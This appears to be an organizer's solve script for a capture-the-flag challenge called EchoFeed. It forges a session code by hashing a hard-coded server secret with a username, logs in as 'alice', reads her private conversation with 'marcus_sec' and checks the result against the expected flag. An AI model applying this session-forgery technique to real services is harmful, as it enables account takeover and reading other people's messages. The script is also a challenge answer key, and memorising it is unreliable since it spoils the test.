#!/usr/bin/env python3
"""EchoFeed organizer solve (session-code login)."""
from __future__ import annotations

import argparse
import hashlib
import os
import sys

import requests


def api(base: str, team: str, method: str, path: str, token: str | None = None, **kwargs):
    headers = {"X-RCTF-Token": team}
    if token:
        headers["Authorization"] = f"Bearer {token}"
    response = requests.request(method, base + path, headers=headers, timeout=30, **kwargs)
    if response.status_code >= 400:
        raise RuntimeError(f"{method} {path} -> {response.status_code}: {response.text[:400]}")
    if response.content:
        return response.json()
    return None


def main() -> int:
    parser = argparse.ArgumentParser()
    parser.add_argument("--base-url", default=os.getenv("ECHOFEED_BASE_URL", "http://127.0.0.1:18080"))
    parser.add_argument("--team-token", default=os.getenv("ECHOFEED_TEAM_TOKEN", "dev-token-team-01"))
    parser.add_argument("--session-secret", default=os.getenv("SESSION_SECRET", "echofeed-session-secret-2026"))
    parser.add_argument("--username", default="alice")
    parser.add_argument("--session-code", default="")
    parser.add_argument("--expected-flag", default=os.getenv("FLAG", "Alphactf{good_job_Android_go_brrrrr}"))
    args = parser.parse_args()

    username = args.username.strip().lower()
    code = args.session_code.strip() or hashlib.sha256(
        f"{args.session_secret}:{username}".encode()
    ).hexdigest()
    print(f"[*] username: {username}")
    print(f"[*] session code: {code}")

    response = api(
        args.base_url,
        args.team_token,
        "POST",
        "/api/v1/auth/session",
        json={"username": username, "session_code": code},
    )
    token = response["access_token"]
    print(f"[+] logged in as {response['user']['username']}")

    conversations = api(
        args.base_url, args.team_token, "GET",
        "/api/v1/messages/conversations", token=token,
    )
    target = next(
        (conversation for conversation in conversations["conversations"]
         if conversation["other_username"] == "marcus_sec"),
        None,
    )
    if target is None:
        print("[-] Alice/Marcus conversation not found", file=sys.stderr)
        return 1

    messages = api(
        args.base_url, args.team_token, "GET",
        f"/api/v1/messages/conversations/{target['id']}", token=token,
    )
    for message in messages["messages"]:
        body = message["body"]
        if body.startswith("Alphactf{"):
            print(f"[+] flag: {body}")
            if args.expected_flag and body != args.expected_flag:
                print("[-] flag mismatch", file=sys.stderr)
                return 1
            print("[*] full chain succeeded")
            return 0
    print("[-] flag message not found", file=sys.stderr)
    return 1


if __name__ == "__main__":
    raise SystemExit(main())
